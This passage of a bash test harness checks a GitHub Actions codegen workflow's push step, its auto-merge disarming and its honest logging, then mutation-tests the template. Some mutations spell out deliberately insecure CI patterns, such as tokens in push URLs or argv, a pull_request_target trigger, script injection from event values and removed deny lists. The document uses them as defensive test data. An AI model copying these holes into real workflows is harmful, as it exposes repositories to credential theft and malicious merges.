    cg_ff && return 1
    R="$CGW/c-body2"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
    printf 'const injected = 1;\n' >> "$R/$CG_REQ"; git -C "$R" add -A
    cg_sub "new generated code over a moved lockfile" "$R"
    body="$(cat "$R.rt/codegen-review.md" 2>/dev/null)"
    for name in '-    version: "4.11.1"' '+    version: "4.12.0"'; do
        grep -qF -- "$name" <<<"$body" || cg_fail "the review body does not show the lockfile change: $name"
    done
    return "$cg_rc"
}

cg_exec_push() {
    cg_rc=0
    local name new_head

    # ── push-codegen ──
    cg_stub
    cg_push_repo push-ws false true; cg_run_push false || cg_fail "not substantive: the push step failed: $(tail -n1 "$CGW/out")"
    [ "$(cg_remote_head)" = "$(git -C "$PR_R" rev-parse HEAD)" ] || cg_fail "not substantive: the remote branch did not advance"
    [ "$(git -C "$PR_R" log -1 --format='%an <%ae>')" = "$CG_BOT <4242+$CG_BOT@users.noreply.github.com>" ] \
        || cg_fail "the commit is not authored by the App bot"
    [ "$(git -C "$PR_R" log -1 --format=%s)" = "$SUBJ" ] || cg_fail "the commit subject is not the codegen subject"
    # #696: the verdict is written INTO the commit (the impl's enqueue step reads it).
    grep -qxF 'Codegen-Review: not-required' <<<"$(git -C "$PR_R" log -1 --format=%b)" || cg_fail "not substantive: the commit lacks the Codegen-Review: not-required trailer the impl arms on"
    ! cg_called 'pr merge' || cg_fail "not substantive: auto-merge was disabled anyway"
    ! cg_called 'pr comment' || cg_fail "not substantive: a review comment was posted anyway"
    [ "$(cat "$GHS/armed")" = true ] || cg_fail "not substantive: auto-merge is no longer armed"
    cg_ff && return 1

    cg_push_repo push-sub false true; printf 'REVIEW BODY\n' > "$PR_R.rt/codegen-review.md"
    cg_run_push true || cg_fail "substantive: the push step failed: $(tail -n1 "$CGW/out")"
    if grep -qF 'Codegen-Review' <<<"$(git -C "$PR_R" log -1 --format=%b)"; then cg_fail "substantive: the commit carries a Codegen-Review trailer, so the impl would arm unreviewed generated code"; fi
    cg_called 'pr merge --disable-auto 2401' || cg_fail "substantive: auto-merge was not disabled"
    [ "$(cat "$GHS/remote_at_disable" 2>/dev/null)" = "$OLD_HEAD" ] || cg_fail "substantive: auto-merge was not disarmed BEFORE the push"
    [ "$(cg_remote_head)" = "$(git -C "$PR_R" rev-parse HEAD)" ] || cg_fail "substantive: the commit was not pushed after disarming"
    grep -qx 'REVIEW BODY' "$GHS/comment" 2>/dev/null || cg_fail "substantive: the classifier's review body was not posted"
    # #720: what the comment and the log claim is what was done (here: armed, not queued).
    new_head="$(git -C "$PR_R" rev-parse HEAD)"
    grep -qF -- "gh pr merge --auto --match-head-commit $new_head 2401" "$GHS/comment" 2>/dev/null || cg_fail "substantive: the comment does not name the bound arm command of the pushed head"
    grep -qF -- 'every check on' "$GHS/comment" 2>/dev/null || cg_fail "substantive: the comment does not say to wait for every check"
    grep -qF -- "disabled the PR's auto-merge" "$GHS/comment" 2>/dev/null || cg_fail "substantive, armed: the comment does not say auto-merge was disabled"
    ! grep -qF -- 'dequeued the PR' "$GHS/comment" 2>/dev/null || cg_fail "substantive, armed but not queued: the comment claims a dequeue"
    ! grep -qiF -- 're-arm' "$GHS/comment" 2>/dev/null || cg_fail "substantive: the comment says re-arm for a PR this workflow never armed"
    grep -qF -- 'dequeued=false, auto-merge disabled=true' "$CGW/out" || cg_fail "substantive, armed: the log does not say what was done"
    cg_ff && return 1

    cg_push_repo push-unset false true; cg_run_push UNSET || cg_fail "no classification output: the push step failed"
    cg_called 'pr merge --disable-auto' || cg_fail "a missing classification was not treated as substantive"
    grep -qF 'needs a human review' "$GHS/comment" 2>/dev/null || cg_fail "no fallback review comment for a missing classification"
    cg_ff && return 1
    cg_push_repo push-garbage false true; cg_run_push maybe || cg_fail "a garbage classification: the push step failed"
    cg_called 'pr merge --disable-auto' || cg_fail "a classification other than an explicit false was not treated as substantive"
    cg_ff && return 1

    cg_push_repo push-queued true false; cg_run_push true || cg_fail "queued: the push step failed: $(tail -n1 "$CGW/out")"
    cg_called dequeuePullRequest || cg_fail "substantive while queued: the PR was not dequeued"
    grep -qF -- 'dequeued the PR before pushing' "$GHS/comment" 2>/dev/null || cg_fail "substantive while queued: the comment does not say the PR was dequeued"
    ! grep -qF -- 'disabled' "$GHS/comment" 2>/dev/null || cg_fail "substantive while queued (not armed): the comment claims a disable that never happened"
    grep -qF -- 'dequeued=true, auto-merge disabled=false' "$CGW/out" || cg_fail "substantive while queued: the log does not say what was done"
    [ "$(cg_remote_head)" = "$(git -C "$PR_R" rev-parse HEAD)" ] || cg_fail "substantive while queued: not pushed after dequeuing"
    cg_ff && return 1

    cg_push_repo push-both true true; cg_run_push true || cg_fail "queued and armed: the push step failed: $(tail -n1 "$CGW/out")"
    grep -qF -- 'dequeued the PR and disabled its auto-merge' "$GHS/comment" 2>/dev/null || cg_fail "queued and armed: the comment does not say both were done"
    grep -qF -- 'dequeued=true, auto-merge disabled=true' "$CGW/out" || cg_fail "queued and armed: the log does not say both were done"
    cg_ff && return 1
    cg_push_repo push-neither false false; cg_run_push true || cg_fail "neither queued nor armed: the push step failed: $(tail -n1 "$CGW/out")"
    grep -qF -- 'neither queued nor armed' "$GHS/comment" 2>/dev/null || cg_fail "neither queued nor armed: the comment does not say there was nothing to disable"
    for name in 'disabled' 'dequeued the PR'; do
        ! grep -qF -- "$name" "$GHS/comment" 2>/dev/null || cg_fail "neither queued nor armed: the comment claims '$name', which never happened"
    done
    ! cg_called dequeuePullRequest && ! cg_called 'pr merge' || cg_fail "neither queued nor armed: the push step ran a disarm anyway"
    grep -qF -- 'dequeued=false, auto-merge disabled=false' "$CGW/out" || cg_fail "neither queued nor armed: the log does not say nothing was done"
    cg_ff && return 1

    cg_push_repo push-failclear false true; touch "$GHS/fail_but_clears"
    cg_run_push true || cg_fail "a disable that failed but left the PR unarmed: the push step failed: $(tail -n1 "$CGW/out")"
    if grep -qF -- 'disabled' "$GHS/comment" 2>/dev/null; then cg_fail "a disable that failed: the comment claims it happened"; fi
    grep -qF -- 'neither queued nor armed' "$GHS/comment" 2>/dev/null || cg_fail "a disable that failed: the comment does not fall back to 'nothing done'"
    grep -qF -- 'auto-merge disabled=false' "$CGW/out" || cg_fail "a disable that failed: the log claims a disable"
    cg_ff && return 1

    cg_push_repo push-failclearq true false; touch "$GHS/fail_dequeue_clears"
    cg_run_push true || cg_fail "a dequeue that failed but left the PR out of the queue: the push step failed: $(tail -n1 "$CGW/out")"
    if grep -qF -- 'dequeued' "$GHS/comment" 2>/dev/null; then cg_fail "a dequeue that failed: the comment claims it happened"; fi
    grep -qF -- 'neither queued nor armed' "$GHS/comment" 2>/dev/null || cg_fail "a dequeue that failed: the comment does not fall back to 'nothing done'"
    grep -qF -- 'dequeued=false' "$CGW/out" || cg_fail "a dequeue that failed: the log claims a dequeue"
    cg_ff && return 1

    cg_push_repo push-faildisarm false true; touch "$GHS/fail_disable"
    if cg_run_push true; then cg_fail "a failed disarm did not fail the push step"; fi
    grep -qF "not pushing substantive generated code to an armed PR" "$CGW/out" || cg_fail "a failed disarm does not name the refusal"
    [ "$(cg_remote_head)" = "$OLD_HEAD" ] || cg_fail "a failed disarm still pushed"
    ! cg_called 'pr comment' || cg_fail "a failed disarm still posted a comment"
    return "$cg_rc"
}

cg_exec() { # <codegen template> — 0 when every executed rule holds
    cg_rc=0
    cg_ctx "$1" || return 1
    local k rc=0
    k="$({ cat "$VAL"; printf '%s\n' "$SUBJ"; } | cksum | awk '{print $1 "-" $2}')"
    ccache_run cg-val "$k" cg_exec_validate || { rc=1; [ "$in_mut" -eq 1 ] && return 1; }
    k="$(cksum < "$GLB" | awk '{print $1 "-" $2}')"
    ccache_run cg-glob "$k" cg_exec_glob || { rc=1; [ "$in_mut" -eq 1 ] && return 1; }
    k="$({ cat "$CLS"; printf '%s\n' "$SUBJ"; } | cksum | awk '{print $1 "-" $2}')"
    ccache_run cg-cls "$k" cg_exec_classify || { rc=1; [ "$in_mut" -eq 1 ] && return 1; }
    k="$({ cat "$PSH"; printf '%s\n' "$SUBJ"; } | cksum | awk '{print $1 "-" $2}')"
    ccache_run cg-push "$k" cg_exec_push || rc=1
    return "$rc"
}

echo "deps-cadence codegen:"
[ -r "$CODEGEN" ] || { bad "missing template: $CODEGEN"; exit 1; }
if out="$(cg_static "$CODEGEN" "$IMPL")"; then
    ok "the codegen template holds every static rule (trigger and gates, no secret in regen, one late scoped mint, hooks off, token out of argv, fail closed, no -w)"
else
    while IFS= read -r l; do bad "$l"; done <<<"$out"
fi
if out="$(cg_exec "$CODEGEN")"; then
    ok "the extracted blocks hold every executed rule (hostile patches, glob-to-re, the empty-line classifier, disarm-before-push)"
else
    while IFS= read -r l; do bad "$l"; done <<<"$out"
fi

# cgmutate <name> <static|exec|both> <from> <to> — LITERAL replacement in a copy.
_cgmutate() {
    local name="$1" kind="$2" mt="$WORK/mut-codegen.yml" cg_out
    FROM="$3" TO="$4" perl -0pe 's/\Q$ENV{FROM}\E/$ENV{TO}/g' "$CODEGEN" > "$mt"
    if cmp -s "$mt" "$CODEGEN"; then bad "mutation ($name) changed nothing, so it proves nothing (template reworded?)"; return; fi
    if [ "$kind" != exec ] && cg_out="$(cg_static "$mt" "$IMPL" 2>&1)"; then bad "mutation ($name) PASSED the static check — the gate cannot catch it"; return; fi
    if [ "$kind" != exec ] && [ -n "${5-}" ] && ! grep -qF -- "$5" <<<"$cg_out"; then bad "mutation ($name) failed, but not for the expected reason ($5)"; return; fi
    if [ "$kind" = exec ] && cg_exec "$mt" >/dev/null 2>&1; then bad "mutation ($name) PASSED the executed check — the gate cannot catch it"; return; fi
    ok "mutation ($name) fails the check"
}
_cgmutate_impl() { # <name> <from> <to> — a mutation of the IMPL seen by the codegen static check
    local mi="$WORK/mut-impl-cg.yml"
    FROM="$2" TO="$3" perl -0pe 's/\Q$ENV{FROM}\E/$ENV{TO}/g' "$IMPL" > "$mi"
    if cmp -s "$mi" "$IMPL"; then bad "mutation ($1) changed nothing, so it proves nothing"; return; fi
    if cg_static "$CODEGEN" "$mi" >/dev/null 2>&1; then bad "mutation ($1) PASSED the check — the gate cannot catch it"; else ok "mutation ($1) fails the check"; fi
}

cgmutate() { mut_mine || return 0; in_mut=1; _cgmutate "$@"; in_mut=0; }
cgmutate_impl() { mut_mine || return 0; in_mut=1; _cgmutate_impl "$@"; in_mut=0; }

BOT_AUTHOR="github.event.pull_request.user.login == '$CG_BOT' &&"
cgmutate "setup-bun built-in cache left on (file arm)" static $'          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n          no-cache: true\n' $'          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n' 'setup-bun step without'
cgmutate "setup-bun built-in cache left on (literal arm)" static $'          bun-version: \'{{BUN_VERSION}}\'\n          no-cache: true\n' $'          bun-version: \'{{BUN_VERSION}}\'\n' 'setup-bun step without'
cgmutate "setup-node built-in cache left on (file arm)" static $'          node-version-file: \'{{NODE_VERSION_FILE}}\'\n          package-manager-cache: false\n' $'          node-version-file: \'{{NODE_VERSION_FILE}}\'\n' 'setup-node step without'
cgmutate "setup-node built-in cache left on (literal arm)" static $'          node-version: \'{{NODE_VERSION}}\'\n          package-manager-cache: false\n' $'          node-version: \'{{NODE_VERSION}}\'\n' 'setup-node step without'
cgmutate "setup-bun no-cache set false" static 'no-cache: true' 'no-cache: false' 'setup-bun step without'
cgmutate "setup-bun no-cache replaced by a nested list item" static $'          no-cache: true\n' $'          extra:\n            - x\n' 'setup-bun step without'
cgmutate "setup-node cache switched on" static 'package-manager-cache: false' 'package-manager-cache: true' 'setup-node step without'
cgmutate "setup-bun renamed (zero steps classified)" static 'uses: oven-sh/setup-bun@' 'uses: example/setup-bun-renamed@' 'expected 2 setup-bun steps'
cgmutate "setup-node renamed (zero steps classified)" static 'uses: actions/setup-node@' 'uses: example/setup-node-renamed@' 'expected 2 setup-node steps'
cgmutate "setup-bun in the name-first form, cache left on" static $'      - uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0\n        with:\n          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n          no-cache: true\n' $'      - name: Set up bun\n        uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0\n        with:\n          bun-version-file: \'{{BUN_VERSION_FILE}}\'\n' 'setup-bun step without'
cgmutate "flutter cache switched on" static $'          flutter-version: ${{ steps.flutter_pin.outputs.version }}\n' $'          flutter-version: ${{ steps.flutter_pin.outputs.version }}\n          cache: true\n' 'step sets a cache input'
cgmutate "rust cache switched on" static $'          toolchain: ${{ steps.rust_pin.outputs.toolchain }}\n' $'          toolchain: ${{ steps.rust_pin.outputs.toolchain }}\n          cache: true\n' 'step sets a cache input'
cgmutate "pull_request_target trigger" static $'on:\n  pull_request:' $'on:\n  pull_request_target:'
cgmutate "regen drops the author gate" static "    if: >-
      $BOT_AUTHOR
      startsWith(github.event.pull_request.head.ref, 'chore/deps-') &&
      github.event.pull_request.head.repo.full_name == github.repository
    # Ephemeral" "    if: >-
      startsWith(github.event.pull_request.head.ref, 'chore/deps-') &&
      github.event.pull_request.head.repo.full_name == github.repository
    # Ephemeral"
cgmutate "push drops the sender gate" static "      github.event.sender.login == '$CG_BOT' &&"$'\n' ''
cgmutate "push drops the head-repo gate" static $'      startsWith(github.event.pull_request.head.ref, \'chore/deps-\') &&\n      github.event.pull_request.head.repo.full_name == github.repository\n    runs-on: ubuntu-latest\n    timeout-minutes: 10' $'      startsWith(github.event.pull_request.head.ref, \'chore/deps-\')\n    runs-on: ubuntu-latest\n    timeout-minutes: 10'
cgmutate "push runs when regen found nothing" static "      needs.regen.outputs.changed == 'true' &&"$'\n' ''
cgmutate "secret in the regen job" static $'    outputs:\n      changed: ${{ steps.patch.outputs.changed }}' $'    outputs:\n      changed: ${{ steps.patch.outputs.changed }}\n    env:\n      KEY: ${{ secrets.PLATFORM_WRITER_APP_PRIVATE_KEY }}'
CGMINT="$(sed -n '/^      - name: Mint GitHub App token$/,/^          permission-pull-requests: write$/p' "$CODEGEN")"
cgmutate "App token minted in regen" static $'      - name: Regenerate\n' "$CGMINT"$'\n\n      - name: Regenerate\n'
cgmutate "App token minted before validation" static $'      - name: Validate and apply the codegen patch\n' "$CGMINT"$'\n\n      - name: Validate and apply the codegen patch\n'
cgmutate "mint without a repository scope" static $'          repositories: ${{ github.event.repository.name }}\n' ''
cgmutate "mint asks for workflows write" static $'          permission-pull-requests: write\n' $'          permission-pull-requests: write\n          permission-workflows: write\n'
cgmutate "GITHUB_TOKEN fallback" static 'GH_TOKEN: ${{ steps.app_token.outputs.token }}' 'GH_TOKEN: ${{ steps.app_token.outputs.token || secrets.GITHUB_TOKEN }}'
cgmutate "built-in token granted write" static $'permissions:\n  contents: read\n\n# One run' $'permissions:\n  contents: write\n\n# One run'
cgmutate "a package manager in push" static $'      - name: Classify the regenerated diff\n' $'      - name: Install\n        run: npm install\n\n      - name: Classify the regenerated diff\n'
cgmutate "a third-party action in push" static $'      - name: Classify the regenerated diff\n' $'      - uses: octo-org/helper@v1\n\n      - name: Classify the regenerated diff\n'
cgmutate "self-hosted runner" static $'    runs-on: ubuntu-latest\n    timeout-minutes: 30' $'    runs-on: [self-hosted, linux]\n    timeout-minutes: 30'
cgmutate "checkout persists credentials" static $'          fetch-depth: 0\n          persist-credentials: false' $'          fetch-depth: 0'
cgmutate "event value interpolated into a script" static $'          set -euo pipefail\n          bash -euo pipefail -c "$CODEGEN_COMMAND"' $'          set -euo pipefail\n          echo "${{ github.event.pull_request.head.ref }}"\n          bash -euo pipefail -c "$CODEGEN_COMMAND"'
cgmutate "continue-on-error" static $'        id: classify\n' $'        id: classify\n        continue-on-error: true\n'
cgmutate "token in the push URL" static $'git "${nohooks[@]}" -c credential.helper= \\\n            -c \'credential.helper=!f() { echo username=x-access-token; echo "password=$GH_TOKEN"; }; f\' \\\n            push "${GITHUB_SERVER_URL}/${GITHUB_REPOSITORY}.git"' 'git "${nohooks[@]}" push "https://x-access-token:${GH_TOKEN}@github.com/${GITHUB_REPOSITORY}.git"'
cgmutate "token expanded into argv" static $'-c \'credential.helper=!f() { echo username=x-access-token; echo "password=$GH_TOKEN"; }; f\'' $'-c "credential.helper=!f() { echo username=x-access-token; echo password=$GH_TOKEN; }; f"'
cgmutate "global git config honoured in push" static $'          export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null\n          nohooks=(-c core.hooksPath=/dev/null -c core.fsmonitor=false)\n          # Fail closed' $'          nohooks=(-c core.hooksPath=/dev/null -c core.fsmonitor=false)\n          # Fail closed'
cgmutate "hooks run on commit" static 'git "${nohooks[@]}" commit' 'git commit'
cgmutate "hooks run on ls-files in the validator" static 'git "${nohooks[@]}" ls-files -s' 'git ls-files -s'
cgmutate "classifier ignores whitespace (-w)" static 'diff --cached --unified=0 --no-color' 'diff --cached -w --unified=0 --no-color'
cgmutate "classifier ignores blank lines" static 'diff --cached --unified=0 --no-color' 'diff --cached --ignore-blank-lines --unified=0 --no-color'
cgmutate "classifier honours GIT_EXTERNAL_DIFF" static 'env -u GIT_EXTERNAL_DIFF -u GIT_DIFF_OPTS LC_ALL=C git "${nohooks[@]}" \'$'\n                -c color.ui=false' 'LC_ALL=C git "${nohooks[@]}" \'$'\n                -c color.ui=false'
cgmutate "classifier defaults to auto-mergeable" static $'          substantive=true\n          reason="classification failed' $'          substantive=false\n          reason="classification failed'
cgmutate "push defaults to auto-mergeable" static $'          substantive=true\n          [ "${SUBSTANTIVE:-}" = "false" ] && substantive=false' $'          substantive=false\n          [ "${SUBSTANTIVE:-}" = "true" ] && substantive=true'
cgmutate "loop breaker removed" static 'refusing to push again' 'pushing again'
cgmutate "globs read with an unquoted expansion" static 'read -r -a globs <<<"$CODEGEN_GLOBS"' 'globs=($CODEGEN_GLOBS)'
cgmutate "deny list removed" static $'denied=\'^\\.git(hub)?/|' $'denied=\'^NEVER/|'
cgmutate "flutter reader drifts from the impl's" static $'if ! [[ "$v" =~ ^[0-9]+\\.[0-9]+\\.[0-9]+$ ]]; then\n            echo "::error::$PIN_FILE does not pin an exact Flutter' $'if ! [[ "$v" =~ ^[0-9]+\\.[0-9]+(\\.[0-9]+)?$ ]]; then\n            echo "::error::$PIN_FILE does not pin an exact Flutter'
cgmutate_impl "the impl's validator calls git ls-files without nohooks" 'git "${nohooks[@]}" ls-files -s' 'git ls-files -s'
cgmutate_impl "the impl's commit loses nohooks" 'git "${nohooks[@]}" commit' 'git commit'
# Executed rules.
cgmutate "branch check removed" exec '[[ "$HEAD_REF" =~ ^chore/deps-[0-9]{4}-(0[1-9]|1[0-2])$ ]] \'$'\n            || reject' 'true \'$'\n            || reject'
cgmutate "loop breaker never fires" exec '[ "$(git "${nohooks[@]}" log -1 --format=%s)" = "$CODEGEN_SUBJECT" ]' '[ "never" = "$CODEGEN_SUBJECT" ]'
cgmutate "allowlist check removed" exec '[[ "$path" =~ $allowed ]] || reject "$path is outside the generated-file paths"' 'true'
# Dropping any single file-name alternative from the regex must fail the executed gate.
cg_deny_line="$(sed -n "s/^ *denied='\(.*\)'\$/\1/p" "$CODEGEN" | head -1)"
cg_deny_alts="${cg_deny_line#*(^|/)(}"; cg_deny_alts="${cg_deny_alts%)\$}"
IFS='|' read -r -a cg_alts <<<"$cg_deny_alts"
for cg_i in "${!cg_alts[@]}"; do
    cg_rest=""; for cg_j in "${!cg_alts[@]}"; do [ "$cg_j" = "$cg_i" ] || cg_rest+="${cg_rest:+|}${cg_alts[$cg_j]}"; done
    cgmutate "deny list loses ${cg_alts[$cg_i]}" exec "(^|/)($cg_deny_alts)\$" "(^|/)($cg_rest)\$"
done
[ "${#cg_alts[@]}" -ge 21 ] || bad "the deny list parsed to ${#cg_alts[@]} file-name alternatives, expected at least 21"
cgmutate "deny list check removed" exec 'if [[ "$path" =~ $denied ]]; then reject "$path is a workflow, manifest or lockfile"; fi' 'true'
cgmutate "summary (create/delete/rename/mode) check removed" exec '[ -z "$summary" ] || reject' 'true || reject'
cgmutate "binary check removed" exec '[ "$added" != "-" ] || reject "$path is a binary change; generated files are text"' 'true'
cgmutate "odd-path check removed" exec 'if ! [[ "$path" =~ ^[A-Za-z0-9._/@+-]+$ ]] || [[ "$path" == *..* ]]; then' 'if false; then'
cgmutate "regular-file check removed" exec $'[ "$mode" = "100644" ] || [ "$mode" = "100755" ] \\\n              || reject' $'true \\\n              || reject'
cgmutate "glob dot not escaped" exec '[.+@]*) re+="\\${g:0:1}"; g="${g:1}" ;;' '[+@]*) re+="\\${g:0:1}"; g="${g:1}" ;;'
cgmutate "** does not span directories" exec "'**/'*) re+='(.*/)?'; g=\"\${g#'**/'}\" ;;" "'**/'*) re+='[^/]*/'; g=\"\${g#'**/'}\" ;;"
cgmutate "* spans directories" exec "'*'*)   re+='[^/]*';  g=\"\${g#'*'}\" ;;" "'*'*)   re+='.*';  g=\"\${g#'*'}\" ;;"
cgmutate "globs read with an unquoted expansion (executed)" exec 'read -r -a globs <<<"$CODEGEN_GLOBS"' 'globs=($CODEGEN_GLOBS)'
cgmutate "classifier accepts a spaces-only line" exec '/^@@ -[0-9]+(,[0-9]+)? \+[0-9]+(,[0-9]+)? @@/ && mode != "none" { mode = "hunk"; hunks++; next }'$'\n              mode == "hunk" && ($0 == "+" || $0 == "-") {' '/^@@ -[0-9]+(,[0-9]+)? \+[0-9]+(,[0-9]+)? @@/ && mode != "none" { mode = "hunk"; hunks++; next }'$'\n              mode == "hunk" && ($0 ~ /^[+-][[:space:]]*$/) {'
cgmutate "classifier uses -w" exec 'diff --cached --unified=0 --no-color' 'diff --cached -w --unified=0 --no-color'
cgmutate "classifier ignores context lines" exec 'mode == "hunk" && ($0 == "+" || $0 == "-") { changes++; next }' 'mode == "hunk" && ($0 == "+" || $0 == "-" || $0 ~ /^ /) { changes++; next }'
cgmutate "classifier accepts an empty diff" exec 'if (!bad && hunks > 0 && changes > 0)' 'if (!bad)'
cgmutate "classifier trusts a hunk-less file" exec '/^@@ -[0-9]+(,[0-9]+)? \+[0-9]+(,[0-9]+)? @@/ && mode != "none"' '/^@@ -[0-9]+(,[0-9]+)? \+[0-9]+(,[0-9]+)? @@/'
cgmutate "classifier defaults to auto-mergeable (executed)" exec $'          substantive=true\n          reason="classification failed' $'          substantive=false\n          reason="classification failed'
cgmutate "classifier forgets the error path" exec '--no-textconv --no-renames)"; then' '--no-textconv --no-renames || true)"; then'
cgmutate "the comment always claims a disable" exec 'hold_note="The PR was neither queued nor armed when this workflow pushed, so there was nothing to disable."' 'hold_note="This workflow dequeued the PR and disabled its auto-merge before pushing."'
cgmutate "the comment does not bind the arm command to the head" exec '--match-head-commit $new_head $PR_NUMBER' '$PR_NUMBER'
cgmutate "the comment does not wait for every check" exec 'Once every check on' 'Once'
cgmutate "the dequeue is not recorded" exec '                dequeued=true' '                :'
cgmutate "the disable is not recorded" exec '                disabled=true' '                :'
cgmutate "the dequeue is claimed before it succeeds" exec $'              if gh api graphql -f query=\'mutation($id:ID!){dequeuePullRequest(input:{id:$id}){clientMutationId}}\' -f id="$pr_id" >/dev/null; then\n                dequeued=true' $'              dequeued=true\n              if gh api graphql -f query=\'mutation($id:ID!){dequeuePullRequest(input:{id:$id}){clientMutationId}}\' -f id="$pr_id" >/dev/null; then\n                :'
cgmutate "the disable is claimed before it succeeds" exec $'              if gh pr merge --disable-auto "$PR_NUMBER" --repo "$GITHUB_REPOSITORY"; then\n                disabled=true' $'              disabled=true\n              if gh pr merge --disable-auto "$PR_NUMBER" --repo "$GITHUB_REPOSITORY"; then\n                :'
cgmutate "disarm skipped" exec 'if gh pr merge --disable-auto "$PR_NUMBER" --repo "$GITHUB_REPOSITORY"; then' 'if true; then'
cgmutate "disarm failure ignored" exec 'if [ "$queued" != false ] || [ "$armed" != false ]; then' 'if false; then'
cgmutate "dequeue skipped" exec 'if [ "$queued" = true ]; then' 'if false; then'
cgmutate "push before the disarm" exec $'          # Substantive: disarm BEFORE pushing, so the new code is never on an\n          # armed PR, and push nothing if disarming fails.\n          hold_note=""\n          if [ "$substantive" = true ]; then' $'          git "${nohooks[@]}" -c credential.helper= -c \'credential.helper=!f() { echo username=x-access-token; echo "password=$GH_TOKEN"; }; f\' push "${GITHUB_SERVER_URL}/${GITHUB_REPOSITORY}.git" "HEAD:refs/heads/${HEAD_REF}"\n          if [ "$substantive" = true ]; then'
cgmutate "trailer written on a substantive commit" exec '[ "$substantive" = true ] || trailer=(-m "Codegen-Review: not-required")' 'trailer=(-m "Codegen-Review: not-required")'
cgmutate "trailer never written" exec '[ "$substantive" = true ] || trailer=(-m "Codegen-Review: not-required")' ':'
cgmutate "garbage classification stays armed" exec '[ "${SUBSTANTIVE:-}" = "false" ] && substantive=false' '[ "${SUBSTANTIVE:-}" != "true" ] && substantive=false'
cgmutate "no review comment" exec 'gh pr comment "$PR_NUMBER" --repo "$GITHUB_REPOSITORY" --body-file "$body"' 'true'
cgmutate "push commits as nobody" exec 'git config user.name "${APP_SLUG}[bot]"' 'git config user.name "someone"'

# Coverage report for the sharding parent (see shard_coverage_violations).
[ -z "${CADENCE_POLICY_REPORT-}" ] || echo "$mut_seq $mut_ran" > "$CADENCE_POLICY_REPORT"
exit "$fail"
